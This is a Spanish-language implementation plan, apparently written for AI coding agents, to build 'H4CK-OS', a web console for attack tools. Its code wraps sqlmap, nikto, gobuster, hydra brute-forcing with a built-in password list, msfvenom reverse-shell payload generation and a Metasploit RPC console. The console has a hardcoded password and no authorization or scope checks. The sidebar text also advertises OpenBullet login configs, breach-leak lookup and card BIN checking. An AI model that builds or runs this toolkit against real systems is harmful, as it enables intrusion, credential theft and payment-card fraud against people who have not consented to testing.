# H4CK-OS Active Tools — Plan B Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development (recommended) or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Implementar los 7 tools activos (MSF Console, Shell Manager, Dir Fuzzer, Vuln Scanner, SQLi Tester, Brute Force, Payload Gen), añadir un panel Attack Surface a NetScope, y agregar un "?" en el sidebar que explique cada herramienta.

**Architecture:** Backend FastAPI con endpoints SSE que ejecutan herramientas instaladas en Docker (gobuster, nikto, sqlmap, hydra) via `asyncio.create_subprocess_exec`. MSF Console conecta al RPC de Metasploit vía pymetasploit3. Cada tool UI reutiliza un componente `ToolTerminal` genérico. El `?` en el sidebar es un tooltip inline en el NavItem.

**Tech Stack:** FastAPI + asyncio + pymetasploit3 (ya instalado), gobuster/nikto/sqlmap/hydra/msfvenom (ya en Docker), React 18 inline styles.

---

## File Map

| Archivo | Op | Responsabilidad |
|---------|----|-----------------|
| `netscope/src/OSShell.jsx` | Modify | Añadir `help` a cada PAGES entry + NavItem muestra "?" tooltip |
| `netscope/src/components/ToolTerminal.jsx` | Create | Terminal genérico SSE reutilizable para todos los tools |
| `core/server.py` | Modify | Endpoints: dirfuzz, vulnscan, sqli, bruteforce, payload, shells, msf/* |
| `netscope/src/pages/MSFConsole.jsx` | Rewrite | UI completo: Modules tab + Console tab + Sessions tab |
| `netscope/src/pages/DirFuzzer.jsx` | Rewrite | UI gobuster con wordlist y target |
| `netscope/src/pages/VulnScanner.jsx` | Rewrite | UI nikto |
| `netscope/src/pages/SQLiTester.jsx` | Rewrite | UI sqlmap |
| `netscope/src/pages/BruteForce.jsx` | Rewrite | UI hydra con protocolo y credenciales |
| `netscope/src/pages/ShellManager.jsx` | Rewrite | Monitor de reverse shells activas en puertos 4444-4446 |
| `netscope/src/pages/PayloadGen.jsx` | Rewrite | Builder de msfvenom con vista previa del comando |
| `netscope/src/NetScopeApp.jsx` | Modify | Añadir panel Attack Surface tras el escaneo |

---

## Task 1: Nav — "?" help tooltip en el sidebar

**Files:**
- Modify: `c:\Users\MattLpzZ\Downloads\REPOSITORIOS\H4CK-OS\netscope\src\OSShell.jsx`

- [ ] **Step 1: Añadir campo `help` a cada entrada en el array PAGES**

Buscar el array `const PAGES = [` completo y reemplazar:

```jsx
const PAGES = [
  { id: "mission",     icon: "◎",  label: "Mission",      color: "#ff2d55", sub: "Auto Pentest",
    help: "Pipeline completo de pentest automático. Introduce IP o dominio → ejecuta OSINT, enumeración de subdominios, análisis de puertos, web, CVEs y genera un reporte profesional descargable." },
  { id: "netscope",    icon: "⬡",  label: "NetScope",      color: "#32d74b", sub: "Network Intel",
    help: "Scanner de red e inteligencia. Escanea hosts, identifica servicios y versiones, detecta vulnerabilidades y recomienda automáticamente qué herramienta usar para atacar cada servicio." },
  { id: "msf",         icon: "💥", label: "MSF Console",  color: "#ff2d55", sub: "Metasploit",
    help: "Interfaz directa a Metasploit Framework. Busca y ejecuta exploits, gestiona sesiones activas de reverse shell, y lanza listeners para capturar conexiones entrantes." },
  { id: "shells",      icon: "🐚", label: "Shell Manager",color: "#32d74b", sub: "Reverse Shells",
    help: "Monitor de reverse shells entrantes en puertos 4444-4446. Muestra conexiones activas, permite interactuar con sesiones y ejecutar comandos en los sistemas comprometidos." },
  { id: "dirfuzzer",   icon: "📂", label: "Dir Fuzzer",   color: "#0a84ff", sub: "Gobuster",
    help: "Fuerza bruta de rutas y archivos web con Gobuster. Encuentra endpoints ocultos, paneles admin, backups, APIs y archivos de configuración expuestos." },
  { id: "vulnscan",    icon: "🔬", label: "Vuln Scanner", color: "#ff9f0a", sub: "Nikto",
    help: "Escáner de vulnerabilidades web con Nikto. Detecta configuraciones inseguras, versiones vulnerables, headers de seguridad ausentes y archivos sensibles expuestos." },
  { id: "sqli",        icon: "💉", label: "SQLi Tester",  color: "#bf5af2", sub: "SQLMap",
    help: "Testing automático de inyección SQL con SQLMap. Detecta y explota vulnerabilidades SQLi en parámetros de URLs y formularios web. Puede extraer bases de datos completas." },
  { id: "bruteforce",  icon: "🔑", label: "Brute Force",  color: "#ff6b35", sub: "Hydra",
    help: "Ataque de fuerza bruta de credenciales con Hydra. Soporta SSH, FTP, HTTP, MySQL, RDP, Telnet. Usa diccionarios personalizados o la lista integrada de contraseñas comunes." },
  { id: "payloadgen",  icon: "⚡", label: "Payload Gen",  color: "#ffd60a", sub: "msfvenom",
    help: "Generador de payloads con msfvenom. Crea reverse shells, bind shells y stagers para Windows, Linux, Android y más. Genera el comando listo para copiar y ejecutar." },
  { id: "recon",       icon: "🕷", label: "Web Recon",    color: "#0a84ff", sub: "OSINT",
    help: "Reconocimiento web pasivo. Analiza tecnologías, cabeceras HTTP, certificados SSL, fugas de información y estructura del sitio sin interacción directa con el target." },
  { id: "obbuilder",   icon: "⚙",  label: "OB Builder",   color: "#bf5af2", sub: "Config Tool",
    help: "Constructor de configuraciones para OpenBullet y herramientas de testing. Crea configs de login testing para auditoría de sistemas de autenticación." },
  { id: "breachscope", icon: "💧", label: "BreachScope",  color: "#ff2d55", sub: "Leak Intel",
    help: "Buscador de datos filtrados en brechas de seguridad públicas. Busca emails, dominios y usuarios en bases de datos de leaks para identificar credenciales comprometidas." },
  { id: "bincheck",    icon: "💳", label: "BIN Checker",  color: "#bf5af2", sub: "Card Intel",
    help: "Verificador de BINs de tarjetas bancarias. Identifica banco emisor, tipo de tarjeta y país de origen. Útil para auditorías de sistemas de pago en ecommerce." },
];
```

- [ ] **Step 2: Actualizar el componente `NavItem` para mostrar el "?" y el tooltip**

Buscar la función `function NavItem({ page, active, expanded, onClick }) {` completa y reemplazarla:

```jsx
function NavItem({ page, active, expanded, onClick }) {
  const [hover,    setHover]    = useState(false);
  const [showHelp, setShowHelp] = useState(false);

  return (
    <div style={{ position: "relative" }}
         onMouseLeave={() => { setHover(false); setShowHelp(false); }}>
      <button
        onClick={onClick}
        onMouseEnter={() => setHover(true)}
        style={{
          display: "flex", alignItems: "center", gap: 12,
          padding: expanded ? "9px 16px" : "9px 13px",
          background: active ? `${page.color}10` : hover ? "#0c1020" : "transparent",
          border: "none",
          borderLeft: `2px solid ${active ? page.color : "transparent"}`,
          cursor: "pointer",
          color: active ? page.color : hover ? "#8e8e93" : "#4a5568",
          transition: "all .1s",
          width: "100%", textAlign: "left",
          overflow: "hidden",
        }}
      >
        <span style={{ fontSize: 16, minWidth: 20, textAlign: "center" }}>{page.icon}</span>
        {expanded && (
          <div style={{ flex: 1, overflow: "hidden" }}>
            <div style={{ fontSize: 10, fontWeight: 700, letterSpacing: 0.8, whiteSpace: "nowrap" }}>{page.label}</div>
            <div style={{ fontSize: 7, color: active ? `${page.color}70` : "#2a3345", letterSpacing: 0.5, marginTop: 1 }}>{page.sub}</div>
          </div>
        )}
        {expanded && page.help && (
          <button
            onClick={e => { e.stopPropagation(); setShowHelp(v => !v); }}
            style={{
              width: 14, height: 14, borderRadius: "50%", flexShrink: 0,
              background: showHelp ? `${page.color}30` : "transparent",
              border: `1px solid ${showHelp ? page.color : "#1a2235"}`,
              color: showHelp ? page.color : "#2a3345",
              fontSize: 7, fontWeight: 700, cursor: "pointer",
              display: "flex", alignItems: "center", justifyContent: "center",
              lineHeight: 1,
            }}
          >?</button>
        )}
      </button>

      {showHelp && expanded && (
        <div style={{
          position: "absolute", left: 198, top: 0, zIndex: 500,
          width: 220, background: "#04060d",
          border: `1px solid ${page.color}33`,
          borderRadius: 6, padding: "10px 12px",
          boxShadow: `0 4px 20px #00000080, 0 0 0 1px ${page.color}11`,
        }}>
          <div style={{ fontSize: 8, color: page.color, fontWeight: 700,
                        letterSpacing: 1.5, marginBottom: 6 }}>
            {page.icon} {page.label.toUpperCase()}
          </div>
          <div style={{ fontSize: 8, color: "#6a7585", lineHeight: 1.6 }}>
            {page.help}
          </div>
        </div>
      )}
    </div>
  );
}
```

---

## Task 2: `ToolTerminal` — componente SSE genérico reutilizable

**Files:**
- Create: `c:\Users\MattLpzZ\Downloads\REPOSITORIOS\H4CK-OS\netscope\src\components\ToolTerminal.jsx`

- [ ] **Step 1: Crear ToolTerminal.jsx**

```jsx
import { useState, useRef, useEffect } from "react";
import { useWorkspace } from "../context/WorkspaceContext.jsx";

const AI = "http://localhost:7860";

export default function ToolTerminal({
  toolId,          // ID para setToolActive
  title,           // "DIR FUZZER" etc
  icon,            // "📂"
  color,           // "#0a84ff"
  endpoint,        // "/api/tools/dirfuzz"
  buildBody,       // fn() → object para el POST body
  renderControls,  // fn(running) → JSX inputs
  onResult,        // opcional fn(lines) → llama addLoot etc
}) {
  const { addEvent, setToolActive } = useWorkspace();
  const [running, setRunning]   = useState(false);
  const [lines,   setLines]     = useState([]);
  const [status,  setStatus]    = useState("");
  const abortRef  = useRef(null);
  const scrollRef = useRef(null);

  useEffect(() => {
    if (scrollRef.current) scrollRef.current.scrollTop = scrollRef.current.scrollHeight;
  }, [lines]);

  async function run() {
    const body = buildBody();
    if (!body) return;
    abortRef.current?.abort();
    const ctrl = new AbortController();
    abortRef.current = ctrl;
    setRunning(true);
    setLines([]);
    setStatus("Iniciando...");
    setToolActive(toolId, true);
    addEvent(title, `Iniciando en ${body.target || body.url || ""}`, "info");

    try {
      const resp = await fetch(`${AI}${endpoint}`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(body),
        signal: ctrl.signal,
      });
      const reader  = resp.body.getReader();
      const decoder = new TextDecoder();
      let buf = "";

      while (true) {
        const { done, value } = await reader.read();
        if (done) break;
        buf += decoder.decode(value, { stream: true });
        const parts = buf.split("\n");
        buf = parts.pop();
        for (const part of parts) {
          if (!part.startsWith("data: ")) continue;
          let d; try { d = JSON.parse(part.slice(6)); } catch { continue; }
          if (d.type === "output") {
            setLines(prev => [...prev, { text: d.line, t: d.type }]);
          } else if (d.type === "done") {
            setStatus(`Completado (exit ${d.code})`);
            addEvent(title, `Completado`, "info");
            if (onResult) onResult(lines);
          } else if (d.type === "error") {
            setStatus(`Error: ${d.msg}`);
            setLines(prev => [...prev, { text: `ERROR: ${d.msg}`, t: "error" }]);
          }
        }
      }
    } catch (e) {
      if (e.name !== "AbortError") {
        setStatus("Error de conexión");
        setLines(prev => [...prev, { text: "Error de conexión con el servidor", t: "error" }]);
      }
    } finally {
      setRunning(false);
      setToolActive(toolId, false);
      abortRef.current = null;
    }
  }

  function abort() {
    abortRef.current?.abort();
  }

  const lineColor = t => ({ error: "#ff2d55", warn: "#ffd60a", found: "#32d74b" }[t] || "#4a7560");

  return (
    <div style={{ display: "flex", flexDirection: "column", height: "100%",
                  background: "#060810", fontFamily: "'IBM Plex Mono',monospace" }}>

      {/* Header */}
      <div style={{ height: 44, display: "flex", alignItems: "center", gap: 10,
                    padding: "0 16px", borderBottom: "1px solid #0e1424", flexShrink: 0 }}>
        <span style={{ fontSize: 16 }}>{icon}</span>
        <span style={{ fontFamily: "'Orbitron',monospace", fontSize: 11, fontWeight: 900,
                        color, letterSpacing: 3 }}>{title}</span>
        <div style={{ flex: 1 }} />
        {status && <span style={{ fontSize: 7, color: "#4a5568", letterSpacing: 1 }}>{status}</span>}
        {running && (
          <button onClick={abort}
                  style={{ background: "#ff2d5510", border: "1px solid #ff2d5540",
                           borderRadius: 5, color: "#ff2d55", fontSize: 9,
                           padding: "4px 12px", cursor: "pointer" }}>
            ⏹ ABORT
          </button>
        )}
      </div>

      <div style={{ flex: 1, display: "flex", overflow: "hidden" }}>

        {/* Controls */}
        <div style={{ width: 300, borderRight: "1px solid #0e1424", display: "flex",
                      flexDirection: "column", padding: 14, gap: 10, flexShrink: 0 }}>
          {renderControls(running)}
          <button onClick={running ? abort : run}
                  style={{
                    marginTop: "auto", padding: "10px",
                    background: running ? "#ff2d5518" : `linear-gradient(135deg,${color},${color}99)`,
                    border: `1px solid ${running ? "#ff2d5544" : color}`,
                    borderRadius: 7, color: running ? "#ff2d55" : "#fff",
                    fontSize: 10, fontWeight: 700, letterSpacing: 2,
                    cursor: "pointer", fontFamily: "'Orbitron',monospace",
                  }}>
            {running ? "⏹ ABORTAR" : "▶ EJECUTAR"}
          </button>
        </div>

        {/* Terminal */}
        <div ref={scrollRef} style={{ flex: 1, overflowY: "auto", padding: "12px 16px",
                                       background: "#02040a" }}>
          {lines.length === 0 && !running && (
            <div style={{ display: "flex", alignItems: "center", justifyContent: "center",
                          height: "100%", opacity: 0.15, flexDirection: "column", gap: 8 }}>
              <div style={{ fontSize: 32, color }}>{icon}</div>
              <div style={{ fontSize: 8, color: "#4a5568", letterSpacing: 2 }}>TERMINAL — ESPERANDO</div>
            </div>
          )}
          {lines.map((l, i) => (
            <div key={i} style={{ fontSize: 9, color: lineColor(l.t), lineHeight: 1.6,
                                   fontFamily: "monospace", wordBreak: "break-all" }}>
              {l.text}
            </div>
          ))}
          {running && (
            <div style={{ fontSize: 9, color: color, animation: "fpulse 1s infinite" }}>▌</div>
          )}
        </div>
      </div>
    </div>
  );
}
```

---

## Task 3: Backend — endpoints para todos los tools activos

**Files:**
- Modify: `c:\Users\MattLpzZ\Downloads\REPOSITORIOS\H4CK-OS\core\server.py`

- [ ] **Step 1: Añadir helper `_sse_exec` y endpoint `/api/tools/dirfuzz`**

Buscar `@app.get("/api/vault/stats")` y añadir ANTES de él:

```python
# ── Tool execution helper ───────────────────────────────────────────────────
async def _sse_exec(cmd: list[str]):
    """Stream stdout of a subprocess as SSE lines."""
    try:
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.STDOUT,
        )
        async for raw in proc.stdout:
            line = raw.decode("utf-8", errors="replace").rstrip()
            if line:
                yield sse({"type": "output", "line": line})
        await proc.wait()
        yield sse({"type": "done", "code": proc.returncode})
    except Exception as e:
        yield sse({"type": "error", "msg": str(e)})

class DirFuzzBody(BaseModel):
    url:      str
    wordlist: str = "/usr/share/dirb/wordlists/common.txt"
    ext:      str = ""

@app.post("/api/tools/dirfuzz")
async def tool_dirfuzz(body: DirFuzzBody):
    url = body.url.strip()
    if not url.startswith("http"):
        url = f"http://{url}"
    cmd = ["gobuster", "dir", "-u", url, "-w", body.wordlist,
           "-t", "20", "--no-color", "-q"]
    if body.ext:
        cmd += ["-x", body.ext]
    return StreamingResponse(
        _sse_exec(cmd),
        media_type="text/event-stream",
        headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"},
    )

class VulnScanBody(BaseModel):
    target: str
    port:   str = "80"

@app.post("/api/tools/vulnscan")
async def tool_vulnscan(body: VulnScanBody):
    target = body.target.strip()
    cmd = ["nikto", "-h", target, "-p", body.port, "-nointeractive"]
    return StreamingResponse(
        _sse_exec(cmd),
        media_type="text/event-stream",
        headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"},
    )

class SQLiBody(BaseModel):
    url:   str
    data:  str = ""   # POST data si aplica
    level: int = 1
    risk:  int = 1

@app.post("/api/tools/sqli")
async def tool_sqli(body: SQLiBody):
    url = body.url.strip()
    cmd = ["sqlmap", "-u", url, "--batch", "--random-agent",
           f"--level={body.level}", f"--risk={body.risk}"]
    if body.data:
        cmd += ["--data", body.data]
    return StreamingResponse(
        _sse_exec(cmd),
        media_type="text/event-stream",
        headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"},
    )

_COMMON_PASS = "\n".join([
    "password","123456","admin","root","test","guest","letmein","welcome",
    "monkey","dragon","master","abc123","pass","1234","qwerty","password1",
    "12345678","admin123","root123","toor","alpine","raspberry","ubuntu",
    "changeme","default","service","support","1q2w3e4r","P@ssw0rd","secret",
])

class BruteBody(BaseModel):
    target:   str
    protocol: str = "ssh"    # ssh, ftp, http-get, mysql, rdp, telnet
    username: str = "admin"
    passwords: str = ""      # one per line; empty = common list
    port:     str = ""

@app.post("/api/tools/bruteforce")
async def tool_bruteforce(body: BruteBody):
    import tempfile, os
    pw_content = body.passwords.strip() or _COMMON_PASS
    with tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False) as f:
        f.write(pw_content)
        pw_file = f.name
    target = body.target.strip()
    cmd = ["hydra", "-l", body.username, "-P", pw_file,
           "-t", "4", "-V", "-f"]
    if body.port:
        cmd += ["-s", body.port]
    if body.protocol in ("http-get", "http-post-form"):
        cmd += [target, body.protocol]
    else:
        cmd += [f"{body.protocol}://{target}"]
    async def _run():
        async for chunk in _sse_exec(cmd):
            yield chunk
        try:
            os.unlink(pw_file)
        except Exception:
            pass
    return StreamingResponse(
        _run(),
        media_type="text/event-stream",
        headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"},
    )

class PayloadBody(BaseModel):
    payload:  str = "linux/x86/shell_reverse_tcp"
    lhost:    str = "192.168.1.100"
    lport:    str = "4444"
    fmt:      str = "elf"     # elf, exe, py, rb, raw, etc.
    encoder:  str = ""
    iterations: int = 0

@app.post("/api/tools/payload")
async def tool_payload(body: PayloadBody):
    cmd = ["msfvenom",
           "-p", body.payload,
           f"LHOST={body.lhost}", f"LPORT={body.lport}",
           "-f", body.fmt, "--platform", "linux",
           "-o", f"/tmp/payload_{body.lport}.{body.fmt}"]
    if body.encoder:
        cmd += ["-e", body.encoder, "-i", str(max(1, body.iterations))]
    return StreamingResponse(
        _sse_exec(cmd),
        media_type="text/event-stream",
        headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"},
    )

@app.get("/api/shells/list")
async def shells_list():
    """Check which reverse shell ports have active listeners/connections."""
    import socket
    result = []
    for port in (4444, 4445, 4446):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect(("0.0.0.0", port))
            s.close()
            result.append({"port": port, "status": "active"})
        except Exception:
            result.append({"port": port, "status": "listening"})
    return {"shells": result}

class MSFBody(BaseModel):
    command: str

@app.post("/api/msf/exec")
async def msf_exec(body: MSFBody):
    """Execute a command via Metasploit RPC console."""
    msf_host = os.getenv("MSF_RPC_HOST", "msf")
    msf_port = int(os.getenv("MSF_RPC_PORT", "55553"))
    msf_pass = os.getenv("MSF_RPC_PASS", "h4ckos")
    try:
        from pymetasploit3.msfrpc import MsfRpcClient
        client  = MsfRpcClient(msf_pass, server=msf_host, port=msf_port, ssl=False)
        console = client.consoles.console()
        console.write(body.command + "\n")
        import asyncio
        await asyncio.sleep(2)
        result  = console.read()
        console.destroy()
        return {"output": result.get("data", ""), "prompt": result.get("prompt", "")}
    except Exception as e:
        return {"output": f"MSF RPC error: {e}", "prompt": ""}

@app.get("/api/msf/sessions")
async def msf_sessions():
    """List active Metasploit sessions."""
    msf_host = os.getenv("MSF_RPC_HOST", "msf")
    msf_port = int(os.getenv("MSF_RPC_PORT", "55553"))
    msf_pass = os.getenv("MSF_RPC_PASS", "h4ckos")
    try:
        from pymetasploit3.msfrpc import MsfRpcClient
        client   = MsfRpcClient(msf_pass, server=msf_host, port=msf_port, ssl=False)
        sessions = client.sessions.list
        return {"sessions": sessions}
    except Exception as e:
        return {"sessions": {}, "error": str(e)}

@app.get("/api/msf/modules")
async def msf_modules(q: str = ""):
    """Search Metasploit modules."""
    msf_host = os.getenv("MSF_RPC_HOST", "msf")
    msf_port = int(os.getenv("MSF_RPC_PORT", "55553"))
    msf_pass = os.getenv("MSF_RPC_PASS", "h4ckos")
    try:
        from pymetasploit3.msfrpc import MsfRpcClient
        client = MsfRpcClient(msf_pass, server=msf_host, port=msf_port, ssl=False)
        results = client.modules.search(q) if q else []
        return {"modules": results[:50]}
    except Exception as e:
        return {"modules": [], "error": str(e)}

```

- [ ] **Step 2: Verificar hot-reload sin errores**

```
docker compose -f "c:/Users/MattLpzZ/Downloads/REPOSITORIOS/H4CK-OS/docker-compose.yml" logs core --tail=10
```
Expected: `Application startup complete.`

---

## Task 4: MSF Console UI

**Files:**
- Rewrite: `c:\Users\MattLpzZ\Downloads\REPOSITORIOS\H4CK-OS\netscope\src\pages\MSFConsole.jsx`

- [ ] **Step 1: Reemplazar MSFConsole.jsx**

```jsx
import { useState, useRef, useEffect } from "react";
import { useWorkspace } from "../context/WorkspaceContext.jsx";

const AI = "http://localhost:7860";

const label = s => s ? s.length > 60 ? s.slice(0, 60) + "…" : s : "";

export default function MSFConsole({ onBack }) {
  const { addEvent, activeTarget, addSession } = useWorkspace();
  const [tab,      setTab]      = useState("console");
  const [input,    setInput]    = useState("");
  const [history,  setHistory]  = useState([]);
  const [sessions, setSessions] = useState({});
  const [modules,  setModules]  = useState([]);
  const [modQ,     setModQ]     = useState("");
  const [loading,  setLoading]  = useState(false);
  const scrollRef = useRef(null);

  useEffect(() => {
    if (scrollRef.current) scrollRef.current.scrollTop = scrollRef.current.scrollHeight;
  }, [history]);

  useEffect(() => { fetchSessions(); }, []);

  async function fetchSessions() {
    try {
      const r = await fetch(`${AI}/api/msf/sessions`);
      const d = await r.json();
      setSessions(d.sessions || {});
    } catch {}
  }

  async function sendCmd(cmd) {
    if (!cmd.trim()) return;
    setHistory(h => [...h, { type: "input", text: cmd }]);
    setInput("");
    setLoading(true);
    try {
      const r = await fetch(`${AI}/api/msf/exec`, {
        method: "POST", headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ command: cmd }),
      });
      const d = await r.json();
      setHistory(h => [...h, { type: "output", text: d.output || "(sin respuesta)" }]);
      addEvent("MSF", `Cmd: ${cmd.slice(0, 40)}`, "info");
      if (cmd.startsWith("use ")) addEvent("MSF", `Módulo cargado: ${cmd.slice(4)}`, "info");
    } catch (e) {
      setHistory(h => [...h, { type: "error", text: `Error: ${e.message}` }]);
    } finally { setLoading(false); }
  }

  async function searchModules() {
    setLoading(true);
    try {
      const r = await fetch(`${AI}/api/msf/modules?q=${encodeURIComponent(modQ)}`);
      const d = await r.json();
      setModules(d.modules || []);
    } catch {}
    setLoading(false);
  }

  const inputStyle = {
    background: "#0a0e18", border: "1px solid #12182a", borderRadius: 5,
    padding: "6px 10px", color: "#e5e5e7", fontSize: 9,
    fontFamily: "inherit", outline: "none", width: "100%", boxSizing: "border-box",
  };

  return (
    <div style={{ display: "flex", flexDirection: "column", height: "100%",
                  background: "#060810", fontFamily: "'IBM Plex Mono',monospace" }}>

      {/* Header */}
      <div style={{ height: 44, display: "flex", alignItems: "center", gap: 10,
                    padding: "0 16px", borderBottom: "1px solid #0e1424", flexShrink: 0 }}>
        <span style={{ fontSize: 16 }}>💥</span>
        <span style={{ fontFamily: "'Orbitron',monospace", fontSize: 11, fontWeight: 900,
                        color: "#ff2d55", letterSpacing: 3 }}>MSF CONSOLE</span>
        <div style={{ flex: 1 }} />
        <button onClick={fetchSessions}
                style={{ background: "transparent", border: "1px solid #12182a",
                         borderRadius: 4, color: "#4a5568", fontSize: 8, padding: "3px 8px", cursor: "pointer" }}>
          ⟳ Sessions
        </button>
      </div>

      {/* Tabs */}
      <div style={{ display: "flex", borderBottom: "1px solid #0e1424", flexShrink: 0 }}>
        {[["console","💻 Console"],["sessions","🐚 Sessions"],["modules","📦 Modules"]].map(([id, lbl]) => (
          <button key={id} onClick={() => setTab(id)}
                  style={{ padding: "7px 14px", fontSize: 8, letterSpacing: 1,
                           background: tab === id ? "#0a0e18" : "transparent",
                           border: "none",
                           borderBottom: tab === id ? "2px solid #ff2d55" : "2px solid transparent",
                           color: tab === id ? "#e5e5e7" : "#4a5568",
                           cursor: "pointer", fontFamily: "inherit" }}>
            {lbl}
          </button>
        ))}
      </div>

      {/* CONSOLE TAB */}
      {tab === "console" && (
        <div style={{ flex: 1, display: "flex", flexDirection: "column", overflow: "hidden" }}>
          <div ref={scrollRef} style={{ flex: 1, overflowY: "auto", padding: "12px 16px", background: "#02040a" }}>
            {history.length === 0 && (
              <div style={{ fontSize: 8, color: "#1a2235", lineHeight: 2 }}>
                {`       =[ metasploit v6 — H4CK-OS MSF Console ]=\n`}
                {`Use "help" to list commands. Target: ${activeTarget || "none"}\n`}
                {`Ejemplo: use exploit/windows/smb/ms17_010_eternalblue\n`}
              </div>
            )}
            {history.map((h, i) => (
              <div key={i} style={{
                fontSize: 9, lineHeight: 1.6, wordBreak: "break-all",
                color: h.type === "input" ? "#32d74b" : h.type === "error" ? "#ff2d55" : "#6a7585",
                fontFamily: "monospace",
              }}>
                {h.type === "input" ? `msf6 > ${h.text}` : h.text}
              </div>
            ))}
            {loading && <div style={{ fontSize: 9, color: "#ff2d55", animation: "fpulse 1s infinite" }}>▌</div>}
          </div>
          <div style={{ padding: "8px 12px", borderTop: "1px solid #0e1424", display: "flex", gap: 8 }}>
            <span style={{ fontSize: 9, color: "#32d74b", alignSelf: "center", flexShrink: 0 }}>msf6 &gt;</span>
            <input value={input} onChange={e => setInput(e.target.value)}
                   onKeyDown={e => e.key === "Enter" && sendCmd(input)}
                   placeholder="use exploit/... · set RHOSTS · run · sessions -l"
                   style={{ ...inputStyle, flex: 1 }} />
            <button onClick={() => sendCmd(input)} disabled={loading}
                    style={{ background: "#ff2d5518", border: "1px solid #ff2d5540",
                             borderRadius: 5, color: "#ff2d55", fontSize: 9,
                             padding: "4px 12px", cursor: "pointer" }}>
              SEND
            </button>
          </div>
          {activeTarget && (
            <div style={{ padding: "4px 12px", borderTop: "1px solid #0e1424",
                          display: "flex", gap: 8 }}>
              {[
                ["set RHOSTS", `set RHOSTS ${activeTarget}`],
                ["sessions -l", "sessions -l"],
                ["help", "help"],
              ].map(([lbl, cmd]) => (
                <button key={lbl} onClick={() => sendCmd(cmd)}
                        style={{ background: "#0a0e18", border: "1px solid #12182a",
                                 borderRadius: 4, color: "#4a5568", fontSize: 7,
                                 padding: "2px 8px", cursor: "pointer" }}>
                  {lbl}
                </button>
              ))}
            </div>
          )}
        </div>
      )}

      {/* SESSIONS TAB */}
      {tab === "sessions" && (
        <div style={{ flex: 1, overflowY: "auto", padding: 14 }}>
          {Object.keys(sessions).length === 0 ? (
            <div style={{ display: "flex", alignItems: "center", justifyContent: "center",
                          height: "80%", flexDirection: "column", gap: 8, opacity: 0.3 }}>
              <div style={{ fontSize: 28, color: "#32d74b" }}>🐚</div>
              <div style={{ fontSize: 8, color: "#4a5568", letterSpacing: 2 }}>SIN SESIONES ACTIVAS</div>
            </div>
          ) : Object.entries(sessions).map(([id, s]) => (
            <div key={id} style={{ background: "#0a0e18", border: "1px solid #0a2010",
                                    borderRadius: 6, padding: "10px 12px", marginBottom: 8 }}>
              <div style={{ fontSize: 9, color: "#32d74b", fontWeight: 700, marginBottom: 4 }}>
                Session {id} — {s.type || "shell"}
              </div>
              <div style={{ fontSize: 8, color: "#4a5568" }}>
                {s.tunnel_peer || s.via_exploit || ""}
              </div>
              <button onClick={() => sendCmd(`sessions -i ${id}`)}
                      style={{ marginTop: 6, background: "#32d74b18", border: "1px solid #32d74b40",
                               borderRadius: 4, color: "#32d74b", fontSize: 7,
                               padding: "2px 8px", cursor: "pointer" }}>
                INTERACT
              </button>
            </div>
          ))}
        </div>
      )}

      {/* MODULES TAB */}
      {tab === "modules" && (
        <div style={{ flex: 1, display: "flex", flexDirection: "column", overflow: "hidden" }}>
          <div style={{ padding: "10px 14px", borderBottom: "1px solid #0e1424",
                        display: "flex", gap: 8 }}>
            <input value={modQ} onChange={e => setModQ(e.target.value)}
                   onKeyDown={e => e.key === "Enter" && searchModules()}
                   placeholder="eternalblue · log4shell · rdp ..."
                   style={{ ...inputStyle, flex: 1 }} />
            <button onClick={searchModules}
                    style={{ background: "#ff2d5518", border: "1px solid #ff2d5540",
                             borderRadius: 5, color: "#ff2d55", fontSize: 9,
                             padding: "4px 12px", cursor: "pointer" }}>
              SEARCH
            </button>
          </div>
          <div style={{ flex: 1, overflowY: "auto", padding: "8px 14px" }}>
            {modules.length === 0 && (
              <div style={{ fontSize: 8, color: "#1a2235", textAlign: "center",
                            marginTop: 40, letterSpacing: 1 }}>
                Busca un módulo para cargarlo en la consola
              </div>
            )}
            {modules.map((m, i) => (
              <div key={i} style={{ padding: "6px 8px", borderBottom: "1px solid #0a0e18",
                                     cursor: "pointer", borderRadius: 4 }}
                   onClick={() => { setTab("console"); sendCmd(`use ${m.fullname || m}`); }}>
                <div style={{ fontSize: 8, color: "#ff2d55" }}>{m.fullname || m}</div>
                {m.description && (
                  <div style={{ fontSize: 7, color: "#2a3345", marginTop: 2 }}>
                    {label(m.description)}
                  </div>
                )}
              </div>
            ))}
          </div>
        </div>
      )}
    </div>
  );
}
```

---

## Task 5: Dir Fuzzer UI

**Files:**
- Rewrite: `c:\Users\MattLpzZ\Downloads\REPOSITORIOS\H4CK-OS\netscope\src\pages\DirFuzzer.jsx`

- [ ] **Step 1: Reemplazar DirFuzzer.jsx**

```jsx
import { useState } from "react";
import { useWorkspace } from "../context/WorkspaceContext.jsx";
import ToolTerminal from "../components/ToolTerminal.jsx";

export default function DirFuzzer({ onBack }) {
  const { activeTarget } = useWorkspace();
  const [url,      setUrl]      = useState("");
  const [wordlist, setWordlist] = useState("/usr/share/dirb/wordlists/common.txt");
  const [ext,      setExt]      = useState("php,html,txt,bak");

  const inputStyle = {
    background: "#0a0e18", border: "1px solid #12182a", borderRadius: 5,
    padding: "6px 10px", color: "#e5e5e7", fontSize: 9,
    fontFamily: "inherit", outline: "none", width: "100%", boxSizing: "border-box",
  };
  const labelStyle = { fontSize: 7, color: "#4a5568", letterSpacing: 1.5, marginBottom: 4 };

  return (
    <ToolTerminal
      toolId="dirfuzzer"
      title="DIR FUZZER"
      icon="📂"
      color="#0a84ff"
      endpoint="/api/tools/dirfuzz"
      buildBody={() => {
        const target = url.trim() || activeTarget;
        if (!target) { alert("Introduce una URL o activa un target en NetScope"); return null; }
        return { url: target, wordlist, ext };
      }}
      renderControls={running => (
        <>
          <div>
            <div style={labelStyle}>URL TARGET</div>
